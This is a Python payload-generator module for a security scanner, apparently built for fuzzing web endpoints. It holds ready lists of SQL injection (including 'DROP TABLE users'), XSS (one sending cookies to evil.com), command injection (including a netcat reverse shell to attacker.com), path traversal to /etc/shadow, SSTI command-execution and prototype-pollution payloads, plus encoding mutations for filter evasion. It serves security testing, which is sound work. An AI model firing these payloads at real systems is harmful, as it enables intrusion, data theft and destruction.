"""Payload generator for security testing and fuzzing.

Generates test payloads for various vulnerability types including:
- SQL injection payloads
- XSS payloads
- Command injection payloads
- Path traversal payloads
- Format string payloads
- NoSQL injection payloads
- JSON injection payloads
- SSTI (Server-Side Template Injection) payloads
"""

from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional, Set
import random
import itertools
from pathlib import Path
import json

from ..utils.logger import Logger

logger = Logger.get_logger("scanner")


@dataclass
class Payload:
    """A single test payload with metadata."""

    value: str
    type: str  # sql, xss, command, path_traversal, format_string, nosql, json, ssti
    name: str = ""
    expected_behavior: str = ""
    severity: str = "medium"
    encoding: str = "raw"  # raw, url, base64, double_url


class PayloadGenerator:
    """Generates and manages security test payloads.

    Provides pre-built payload collections and dynamic generation
    for various vulnerability types.

    Usage:
        gen = PayloadGenerator()
        sql_payloads = gen.get_sql_injection_payloads()
        all_types = gen.generate_batch(count=100)
    """

    def __init__(self) -> None:
        self._custom_payloads: List[Payload] = []

    def get_sql_injection_payloads(self) -> List[Payload]:
        """Get SQL injection test payloads.

        Returns:
            List of SQL injection payloads.
        """
        return [
            Payload("' OR '1'='1", "sql", "Basic tautology", "Authentication bypass", "critical"),
            Payload("' OR 1=1--", "sql", "Comment bypass", "Authentication bypass", "critical"),
            Payload("' UNION SELECT 1,2,3--", "sql", "UNION injection", "Data extraction", "critical"),
            Payload("1' AND 1=1--", "sql", "AND true", "Blind injection test", "high"),
            Payload("1' AND 1=2--", "sql", "AND false", "Blind injection test", "high"),
            Payload("'; DROP TABLE users--", "sql", "Destructive DROP", "Data destruction", "critical"),
            Payload("' WAITFOR DELAY '00:00:05'--", "sql", "Time-based blind", "Time delay detection", "high"),
            Payload("' OR SLEEP(5)--", "sql", "MySQL time-based", "Time delay detection", "high"),
            Payload("1' AND (SELECT 1 FROM users LIMIT 1)=1--", "sql", "Subquery injection", "Data enumeration", "high"),
            Payload("' UNION SELECT @@version,user(),database()--", "sql", "Version extraction", "Information disclosure", "high"),
            Payload("admin'--", "sql", "Comment auth bypass", "Authentication bypass", "critical"),
            Payload("1' ORDER BY 1--", "sql", "Column enumeration", "Schema discovery", "medium"),
            Payload("' OR '1'='1' /*", "sql", "MySQL comment bypass", "Authentication bypass", "critical"),
            Payload("1' AND (SELECT COUNT(*) FROM sysobjects)>0--", "sql", "MSSQL table check", "Schema discovery", "high"),
            Payload("' OR pg_sleep(5)--", "sql", "PostgreSQL time-based", "Time delay detection", "high"),
        ]

    def get_xss_payloads(self) -> List[Payload]:
        """Get XSS test payloads.

        Returns:
            List of XSS payloads.
        """
        return [
            Payload("<script>alert(1)</script>", "xss", "Basic script XSS", "Script execution", "high"),
            Payload("<img src=x onerror=alert(1)>", "xss", "Image onerror XSS", "Script execution", "high"),
            Payload("javascript:alert(1)", "xss", "JavaScript URI XSS", "Script execution", "high"),
            Payload("\" onmouseover=\"alert(1)", "xss", "Event handler XSS", "Event-based execution", "high"),
            Payload("<svg onload=alert(1)>", "xss", "SVG onload XSS", "Script execution", "high"),
            Payload("<body onload=alert(1)>", "xss", "Body onload XSS", "Script execution", "high"),
            Payload("<input onfocus=alert(1) autofocus>", "xss", "Auto-focus XSS", "Script execution", "high"),
            Payload("<details open ontoggle=alert(1)>", "xss", "Details toggle XSS", "Script execution", "high"),
            Payload("'><script>alert(1)</script>", "xss", "HTML injection XSS", "Script execution", "high"),
            Payload("<script>fetch('http://evil.com/'+document.cookie)</script>", "xss", "Cookie theft XSS", "Cookie exfiltration", "critical"),
        ]

    def get_command_injection_payloads(self) -> List[Payload]:
        """Get command injection test payloads.

        Returns:
            List of command injection payloads.
        """
        return [
            Payload("; id", "command", "Semicolon injection", "Command execution", "critical"),
            Payload("| id", "command", "Pipe injection", "Command execution", "critical"),
            Payload("` id`", "command", "Backtick injection", "Command execution", "critical"),
            Payload("$(id)", "command", "Subshell injection", "Command execution", "critical"),
            Payload("& whoami", "command", "Background command", "Command execution", "critical"),
            Payload("|| whoami", "command", "OR operator", "Command execution", "critical"),
            Payload("&& whoami", "command", "AND operator", "Command execution", "critical"),
            Payload("'; cat /etc/passwd;'", "command", "Semicolon with cat", "File disclosure", "critical"),
            Payload("| nc -e /bin/sh attacker.com 4444", "command", "Reverse shell", "Reverse shell", "critical"),
            Payload("; ping -c 10 127.0.0.1", "command", "Time-based ping", "Time delay detection", "high"),
            Payload("$(sleep 5)", "command", "Time-based sleep", "Time delay detection", "high"),
        ]

    def get_path_traversal_payloads(self) -> List[Payload]:
        """Get path traversal test payloads.

        Returns:
            List of path traversal payloads.
        """
        return [
            Payload("../etc/passwd", "path_traversal", "Basic traversal", "File read", "high"),
            Payload("../../etc/passwd", "path_traversal", "Double traversal", "File read", "high"),
            Payload("....//....//etc/passwd", "path_traversal", "Nested traversal", "Bypass", "high"),
            Payload("..%252f..%252fetc/passwd", "path_traversal", "Double URL encoded", "Bypass", "high"),
            Payload("..\\..\\windows\\win.ini", "path_traversal", "Windows traversal", "File read", "high"),
            Payload("%2e%2e%2f%2e%2e%2fetc/passwd", "path_traversal", "URL encoded dots", "Bypass", "high"),
            Payload("....//....//....//etc/shadow", "path_traversal", "Deep traversal", "File read", "critical"),
            Payload("file:///etc/passwd", "path_traversal", "File protocol", "File read", "high"),
            Payload("/etc/passwd", "path_traversal", "Absolute path", "File read", "high"),
            Payload("..;/..;/etc/passwd", "path_traversal", "Semicolon bypass", "Bypass", "medium"),
        ]

    def get_no_sql_injection_payloads(self) -> List[Payload]:
        """Get NoSQL injection test payloads.

        Returns:
            List of NoSQL injection payloads.
        """
        return [
            Payload('{"$gt": ""}', "nosql", "MongoDB $gt operator", "Query manipulation", "high"),
            Payload('{"$ne": null}', "nosql", "MongoDB $ne operator", "Query manipulation", "high"),
            Payload('{"$where": "1==1"}', "nosql", "MongoDB $where injection", "JS injection", "critical"),
            Payload('admin\' || \'a\'==\'a', "nosql", "NoSQL string concat", "Auth bypass", "critical"),
            Payload('{"username": {"$gt": ""}, "password": {"$gt": ""}}', "nosql", "JSON $gt bypass", "Auth bypass", "high"),
            Payload("', $ne: ''", "nosql", "Partial $ne injection", "Query manipulation", "high"),
        ]

    def get_format_string_payloads(self) -> List[Payload]:
        """Get format string test payloads.

        Returns:
            List of format string payloads.
        """
        return [
            Payload("%s%s%s%s%s%s%s%s%s%s", "format_string", "Stack leak", "Memory disclosure", "high"),
            Payload("%x%x%x%x%x%x%x%x", "format_string", "Hex leak", "Memory disclosure", "high"),
            Payload("%n%n%n%n", "format_string", "Write primitive", "Memory corruption", "critical"),
            Payload("%08x.%08x.%08x.%08x", "format_string", "Formatted hex leak", "Memory disclosure", "high"),
            Payload("%*.*s", "format_string", "Width/width specifier", "Memory read", "high"),
        ]

    def get_ssti_payloads(self) -> List[Payload]:
        """Get Server-Side Template Injection test payloads.

        Returns:
            List of SSTI payloads.
        """
        return [
            Payload("{{7*7}}", "ssti", "Jinja2 math test", "Expression evaluation", "high"),
            Payload("${7*7}", "ssti", "Freemarker math test", "Expression evaluation", "high"),
            Payload("#{7*7}", "ssti", "Ruby template test", "Expression evaluation", "high"),
            Payload("{{config}}", "ssti", "Jinja2 config leak", "Configuration disclosure", "high"),
            Payload("{{ ''.__class__.__mro__[2].__subclasses__() }}", "ssti", "Python RCE probe", "RCE", "critical"),
            Payload("{{ cycler.__init__.__globals__.os.popen('id').read() }}", "ssti", "Jinja2 command exec", "Command execution", "critical"),
        ]

    def generate_batch(
        self,
        count: int = 100,
        types: Optional[List[str]] = None,
        include_custom: bool = True,
    ) -> List[str]:
        """Generate a batch of payload strings of specified types.

        Args:
            count: Number of payloads to generate.
            types: List of vulnerability types to include. If None, all types.
            include_custom: Whether to include custom registered payloads.

        Returns:
            List of payload strings.
        """
        all_payloads: List[Payload] = []
        generators = {
            "sql": self.get_sql_injection_payloads,
            "xss": self.get_xss_payloads,
            "command": self.get_command_injection_payloads,
            "path_traversal": self.get_path_traversal_payloads,
            "nosql": self.get_no_sql_injection_payloads,
            "format_string": self.get_format_string_payloads,
            "ssti": self.get_ssti_payloads,
            "json_injection": self._get_json_injection_payloads,
        }

        for type_name, generator_fn in generators.items():
            if types is None or type_name in types:
                all_payloads.extend(generator_fn())

        if include_custom:
            all_payloads.extend(self._custom_payloads)

        # Generate mutations of existing payloads
        mutated = self._mutate_payloads(all_payloads[:20])

        # Combine, shuffle, and limit
        combined = [p.value for p in all_payloads] + mutated
        random.shuffle(combined)

        return combined[:count]

    def _get_json_injection_payloads(self) -> List[Payload]:
        """Get JSON-specific injection payloads.

        Returns:
            List of JSON injection payloads.
        """
        return [
            Payload('{"__proto__": {"admin": true}}', "json_injection", "Prototype pollution", "Object manipulation", "critical"),
            Payload('{"constructor": {"prototype": {"admin": true}}}', "json_injection", "Constructor pollution", "Object manipulation", "critical"),
            Payload('{"$where": "1"}', "json_injection", "MongoDB $where JSON", "Query injection", "critical"),
            Payload('null', "json_injection", "Null value", "Null injection", "low"),
            Payload('{"$gt": ""}', "json_injection", "JSON $gt filter", "Filter manipulation", "medium"),
            Payload('[]', "json_injection", "Empty array", "Type confusion", "low"),
            Payload('[1,2,3]', "json_injection", "Array value", "Type confusion", "low"),
        ]

    def _mutate_payloads(self, base_payloads: List[Payload]) -> List[str]:
        """Generate mutations of existing payloads.

        Args:
            base_payloads: List of payloads to mutate.

        Returns:
            List of mutated payload strings.
        """
        mutated = []
        for payload in base_payloads[:10]:
            value = payload.value

            # URL encoding
            import urllib.parse
            url_encoded = urllib.parse.quote(value, safe='')
            mutated.append(url_encoded)

            # Double URL encoding
            double_encoded = urllib.parse.quote(url_encoded, safe='')
            mutated.append(double_encoded)

            # Unicode variations (simple)
            unicode_map = {
                "'": "\u2019",
                '"': "\u201d",
                "<": "\uff1c",
                ">": "\uff1e",
                "=": "\uff1d",
                "/": "\uff0f",
            }
            unicode_mutated = value
            for original, replacement in unicode_map.items():
                unicode_mutated = unicode_mutated.replace(original, replacement)
            if unicode_mutated != value:
                mutated.append(unicode_mutated)

            # Mixed case mutations
            case_mutated = ""
            for i, char in enumerate(value):
                if i % 2 == 0:
                    case_mutated += char.upper()
                else:
                    case_mutated += char.lower()
            mutated.append(case_mutated)

            # Whitespace mutations
            mutated.append(value.replace(" ", "\t"))
            mutated.append(value.replace(" ", "\n"))
            mutated.append(value.replace(" ", "+"))

        return mutated

    def register_custom_payload(self, payload: Payload) -> None:
        """Register a custom payload for inclusion in test batches.

        Args:
            payload: Payload to register.
        """
        self._custom_payloads.append(payload)

    def register_custom_from_file(self, file_path: str) -> int:
        """Load custom payloads from a JSON file.

        Expected format: list of {"value": "...", "type": "...", ...}

        Args:
            file_path: Path to JSON file.

        Returns:
            Number of payloads loaded.
        """
        path = Path(file_path)
        if not path.exists():
            logger.warning(f"Payload file not found: {file_path}")
            return 0

        try:
            with open(path) as f:
                data = json.load(f)
            for item in data:
                self._custom_payloads.append(Payload(
                    value=item.get("value", ""),
                    type=item.get("type", "custom"),
                    name=item.get("name", ""),
                    expected_behavior=item.get("expected_behavior", ""),
                    severity=item.get("severity", "medium"),
                ))
            logger.info(
                f"Loaded {len(data)} custom payloads from {file_path}",
                extra={"component": "payload_generator"},
            )
            return len(data)
        except (json.JSONDecodeError, IOError) as e:
            logger.error(f"Failed to load payloads from {file_path}: {e}")
            return 0

    def get_payloads_for_endpoint(
        self,
        content_type: str,
        method: str,
    ) -> List[str]:
        """Get appropriate payloads for a specific endpoint type.

        Args:
            content_type: Content type of the endpoint.
            method: HTTP method.

        Returns:
            List of relevant payload strings.
        """
        types = ["sql", "xss", "command", "path_traversal", "format_string"]

        if "json" in content_type:
            types.append("json_injection")
        if method == "POST" or method == "PUT":
            types.append("ssti")

        return self.generate_batch(count=50, types=types)

    def get_summary(self) -> Dict[str, int]:
        """Get summary of available payloads by type.

        Returns:
            Dictionary of type -> payload count.
        """
        summary: Dict[str, int] = {}
        generators = {
            "sql": self.get_sql_injection_payloads,
            "xss": self.get_xss_payloads,
            "command": self.get_command_injection_payloads,
            "path_traversal": self.get_path_traversal_payloads,
            "nosql": self.get_no_sql_injection_payloads,
            "format_string": self.get_format_string_payloads,
            "ssti": self.get_ssti_payloads,
            "json_injection": self._get_json_injection_payloads,
        }

        for type_name, generator_fn in generators.items():
            summary[type_name] = len(generator_fn())

        summary["custom"] = len(self._custom_payloads)
        summary["total"] = sum(summary.values())

        return summary
